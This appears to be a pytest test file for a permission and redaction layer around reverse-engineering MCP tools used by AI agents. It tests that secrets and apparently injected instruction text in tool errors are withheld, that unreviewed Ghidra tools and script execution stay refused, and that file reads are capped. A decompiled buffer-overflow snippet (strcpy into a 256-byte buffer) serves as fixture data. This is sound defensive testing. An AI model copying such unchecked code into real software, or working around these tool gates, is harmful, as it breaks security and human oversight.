    assert "W252SECRET" not in out, "ReTrace's error text reached the harness unredacted"
    assert "done:" not in out and "Do not repeat" not in out
    assert [d["tool"] for d in declared] == ["retrace_add_finding.error"]
    assert declared[0]["project_id"] == "p0a1b2" and declared[0]["redactions"] >= 1


def test_a_withheld_error_reason_still_names_the_tool_and_status(retrace_server):
    _answering(retrace_server, 404, {"error": {"message": "no such project"}}, egress=False)
    out = _harness_refusal(lambda: retrace_server.retrace_findings(project="p0a1b2"))
    assert out.startswith("ReTrace refused retrace_findings (HTTP 404). Its reason is withheld "
                          "(profile says no)")
    assert "no such project" not in out


@pytest.mark.parametrize("failure,said", [("ConnectionError", "is not reachable at"),
                                          ("Timeout", "did not answer within")])
def test_retrace_unreachable_is_a_tool_error_that_says_what_to_do(retrace_server, failure, said):
    exc = getattr(retrace_server.requests, failure)

    def request(method, url, **kwargs):
        raise exc("down")

    retrace_server.requests.request = request
    out = _harness_refusal(lambda: retrace_server.retrace_assessment(project="p0a1b2"))
    assert said in out and "retry" in out.lower()


@pytest.mark.parametrize("tool,kwargs,check", [
    ("retrace_record_evidence", {"tool": "manual:x", "output": "o"}, "retrace_list_evidence"),
    ("retrace_add_finding", {"title": "t", "cwe": "CWE-1", "location": "l", "plain": "p",
                             "description": "d"}, "retrace_findings"),
    ("retrace_record_dataflow", {"source": "recv", "sink": "strcpy"}, "retrace_graph_gaps"),
    ("retrace_set_phase", {"phase": "triage"}, "retrace_workflow"),
])
def test_a_write_that_timed_out_says_it_may_have_been_applied(retrace_server, tool, kwargs,
                                                              check):
    """C2: "Retry once" after a timed-out POST made the harness write twice."""
    def request(method, url, **kw):
        raise retrace_server.requests.Timeout("slow")

    retrace_server.requests.request = request
    out = _harness_refusal(lambda: getattr(retrace_server, tool)(project="p0a1b2", **kwargs))
    assert "MAY HAVE BEEN" in out and check in out and "Retry once" not in out


# The window a refusal is classified on must be the text that is sent (S-L1): redaction shortens,
# so text cut after redaction reached past the window classified before it.
_CODE = ("void FUN_00401000(char *param_1) {\n  char local_108[256];\n  strcpy(local_108, "
         "param_1);\n  if (iVar1 == 0) { return; }\n}\n") * 3
_SHRINKS = ("x " * 10) + " ".join(["a" * 64] * 24) + " "


def test_an_error_is_declared_at_the_class_of_what_is_sent(retrace_server):
    declared = _answering(retrace_server, 422, {"error": {"message": _SHRINKS + _CODE}})
    out = _harness_refusal(lambda: retrace_server.retrace_findings(project="p0a1b2"))
    assert declared[0]["data_class"] == "derived_analysis"
    assert "strcpy(local_108" in out          # it is sent, so it was declared as code


def test_a_result_is_declared_at_the_class_of_what_is_sent(retrace_server):
    long_shrinking = ("a" * 64 + " ") * 300           # ~19.5k chars, redacts to a few thousand
    declared = _answering(retrace_server, 200, {"note": long_shrinking + _CODE})
    out = retrace_server.retrace_list_evidence(project="p0a1b2")
    assert "strcpy(local_108" in out
    assert declared[0]["data_class"] in ("derived_analysis", "artifact_bytes")


def test_a_successful_result_is_still_text(retrace_server):
    out = retrace_server.retrace_projects()
    assert isinstance(out, str) and json.loads(out) == {"ok": True}


# --------------------------------------------------------------------------- R2-19c classify-only
_UPSTREAM_2X = ("get_program_info", "get_function_calls", "read_memory")


@pytest.mark.parametrize("tool", _UPSTREAM_2X)
def test_upstream_ghidramcp_2x_tools_are_classified_but_stay_refused(tool):
    """R2-19c: the three tools only upstream GhidraMCP 2.x offers are reviewed (they read
    Ghidra's program database), but not allow-listed: the bundled bridge does not offer them."""
    manifest = mcp_manifest.registry().get("ghidra")
    assert manifest.tool(tool) is None, "a classify-only tool slipped into the allow-list"
    assert manifest.classified(tool).risk_class == "safe_read"
    decision = policy.resolve_risk(f"ghidra__{tool}")
    assert decision["allowed"] is False and decision["risk_class"] == "safe_read"
    assert "classified" in decision["reason"] and "not allow-listed" in decision["reason"]
    assert decision["capability"].startswith("Upstream GhidraMCP 2.x:")
    assert policy.is_allowed(f"ghidra__{tool}")[0] is False
    assert policy.requires_approval(f"ghidra__{tool}", "autonomous")[0] is True


def test_classify_only_never_changes_a_decision_that_allows_a_tool(tmp_path):
    """C4: under a classifying manifest a classify-only entry must not lower an undeclared tool
    below the server default; it only ever describes a refusal."""
    def resolve(classify_only):
        (tmp_path / "up.json").write_text(json.dumps({
            "manifest_version": 1, "server": "up", "version": "2.0.0",
            "allow_undeclared_tools": True, "default_risk_class": "write_or_patch",
            "tools": [{"name": "list_functions", "risk_class": "safe_read"}],
            "classify_only": classify_only,
        }), encoding="utf-8")
        return ManifestRegistry(tmp_path).resolve("up", "read_memory")

    with_entry = resolve([{"name": "read_memory", "risk_class": "safe_read",
                           "capability": "reads the program image"}])
    without = resolve([])
    assert with_entry["allowed"] is True and with_entry["risk_class"] == "write_or_patch"
    assert {k: with_entry[k] for k in ("allowed", "risk_class", "source")} == \
        {k: without[k] for k in ("allowed", "risk_class", "source")}


def test_a_tool_cannot_be_both_allow_listed_and_classify_only(tmp_path):
    (tmp_path / "up.json").write_text(json.dumps({
        "manifest_version": 1, "server": "up", "version": "2.0.0",
        "tools": [{"name": "read_memory", "risk_class": "safe_read"}],
        "classify_only": [{"name": "Read_Memory ", "risk_class": "safe_read"}],
    }), encoding="utf-8")
    registry = ManifestRegistry(tmp_path)
    assert registry.get("up") is None
    assert "both allow-listed and classify-only" in registry.errors["up"]


def test_a_classify_only_refusal_keeps_the_name_floor(tmp_path):
    (tmp_path / "up.json").write_text(json.dumps({
        "manifest_version": 1, "server": "up", "version": "2.0.0",
        "tools": [{"name": "list_functions", "risk_class": "safe_read"}],
        "classify_only": [{"name": "execute_script", "risk_class": "safe_read"}],
    }), encoding="utf-8")
    registry = ManifestRegistry(tmp_path)
    decision = registry.resolve("up", "execute_script",
                                name_heuristic=policy.name_heuristic("up__execute_script"))
    assert decision["allowed"] is False and decision["risk_class"] == "dynamic_execution"


def test_classify_only_tools_get_no_claude_code_rule():
    """Not enabled anywhere new: Claude Code gets no allow (or ask) for them either."""
    import importlib.util
    from pathlib import Path

    path = Path(__file__).resolve().parent.parent / "scripts" / "claude_permissions.py"
    spec = importlib.util.spec_from_file_location("claude_permissions_w252", str(path))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    for mode in module.GATED:
        rules = module.build(mode)["permissions"]
        listed = set(rules["allow"]) | set(rules["ask"])
        for tool in _UPSTREAM_2X:
            assert f"mcp__ghidra__{tool}" not in listed, (mode, tool)
    assert not {f"mcp__ghidra__{t}" for t in _UPSTREAM_2X} & module.declared_rules()


# --------------------------------------------------------------------------- driver size cap
def test_driver_static_tools_refuse_devices_and_oversized_files(tmp_path, monkeypatch):
    """PoC devzero.py: the static tools read a model-chosen path whole into memory."""
    driver = _load("servers/driver_mcp.py", "driver_srv_t")
    monkeypatch.setattr(driver, "MAX_FILE_BYTES", 1024)
    big = tmp_path / "disk.img"
    with open(big, "wb") as fh:
        fh.truncate(4096)                                      # sparse: nothing is written
    for tool in (driver.find_device_names, driver.list_ioctls, driver.driver_imports_audit,
                 driver.driver_attack_surface):
        assert "over the" in _refused(tool, str(big)), tool
    if os.path.exists("/dev/zero"):
        assert "not found" in _refused(driver.find_device_names, "/dev/zero")
    small = tmp_path / "x.sys"
    small.write_bytes("\\Device\\XYZ".encode("utf-16-le") + b"\x00\x00")
    assert "over the" not in _call(driver.find_device_names, str(small))


# --------------------------------------------------------------------------- W25-3 interplay
class _SettingsRefused(SystemExit):
    """Stands in for W25-3's SettingsFileUnreadable: a SystemExit raised at reforge import."""


def _settings_refused(monkeypatch):
    import types

    def ensure_reforge(**_):                # `settings=True`: the gateway asks for them
        raise _SettingsRefused("settings.json line 3: {\"local_base_url\": \"SECRETVALUE\"")

    monkeypatch.setitem(sys.modules, "_reforge_locator",
                        types.SimpleNamespace(ensure_reforge=ensure_reforge))


def test_an_unreadable_settings_file_is_a_tool_error_not_a_dead_server(retrace_server,
                                                                       monkeypatch):
    """W25-3: reforge raises SystemExit at import for an unreadable settings.json. Caught by
    `except Exception` it was not, and the harness lost the server mid-call with no reason."""
    _settings_refused(monkeypatch)
    out = _harness_refusal(lambda: retrace_server.retrace_findings(project="p0a1b2"))
    assert out.startswith("withheld: ReTrace's settings file cannot be read")
    assert "SECRETVALUE" not in out and "REFORGE_PATH" not in out


def test_an_unreadable_settings_file_leaves_fuzz_on_its_environment_roots(monkeypatch, tmp_path):
    fuzz = _load("servers/fuzz_mcp.py", "fuzz_srv_w253")
    _settings_refused(monkeypatch)
    assert fuzz._retrace_roots() == []
    root = tmp_path / "roots"
    root.mkdir()
    monkeypatch.setenv(fuzz.TARGET_ROOTS_ENV, str(root))
    assert fuzz.target_roots() == [os.path.realpath(root)]


def test_a_large_pasted_log_is_recorded_cut_not_refused(retrace_server):
    """W25-3 answers 413 past 4 MiB; ReTrace keeps 400,000 characters of a record anyway."""
    from reforge import agent_bridge

    assert retrace_server.MAX_EVIDENCE_CHARS == agent_bridge._MAX_RAW
    bodies = []
    real = retrace_server.requests.request

    def recording(method, url, json=None, **kwargs):
        bodies.append((url.rsplit("/api/v1", 1)[1], json))
        if url.endswith("/evidence"):
            return _Response({"evidence_id": "E-0001", "recorded": True})
        return real(method, url, json=json, **kwargs)

    retrace_server.requests.request = recording
    big = "x" * (5 * 1024 * 1024)
    out = json.loads(retrace_server.retrace_record_evidence(tool="manual:log", output=big,
                                                            project="p0a1b2"))
    sent = [b for path, b in bodies if path.endswith("/evidence")][0]
    assert len(sent["output"]) == retrace_server.MAX_EVIDENCE_CHARS
    assert out["evidence_id"] == "E-0001" and out["truncated"] is True
    small = json.loads(retrace_server.retrace_record_evidence(tool="manual:log", output="ok",
                                                              project="p0a1b2"))
    assert "truncated" not in small
